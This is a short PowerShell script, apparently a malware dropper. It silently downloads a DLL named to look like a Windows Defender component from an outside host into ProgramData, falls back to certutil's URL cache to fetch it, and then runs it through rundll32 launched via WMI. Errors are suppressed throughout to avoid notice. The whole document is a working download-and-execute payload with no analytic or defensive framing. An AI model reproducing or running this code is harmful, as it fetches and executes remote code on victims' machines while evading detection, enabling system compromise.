$ErrorActionPreference = 'SilentlyContinue'
$url = 'http://xnetserv.com/wdcore.dll'
$out = Join-Path $env:ProgramData 'wdcore.dll'

try {
  iwr $url -o a -UseBasicParsing -TimeoutSec 120
  mv a $out -Force
} catch { }
if (-not (Test-Path $out)) {
  certutil -urlcache -split -f $url $out
}

if (Test-Path $out) {
  ([wmiclass]'Win32_Process').Create("rundll32 $out,Start")
}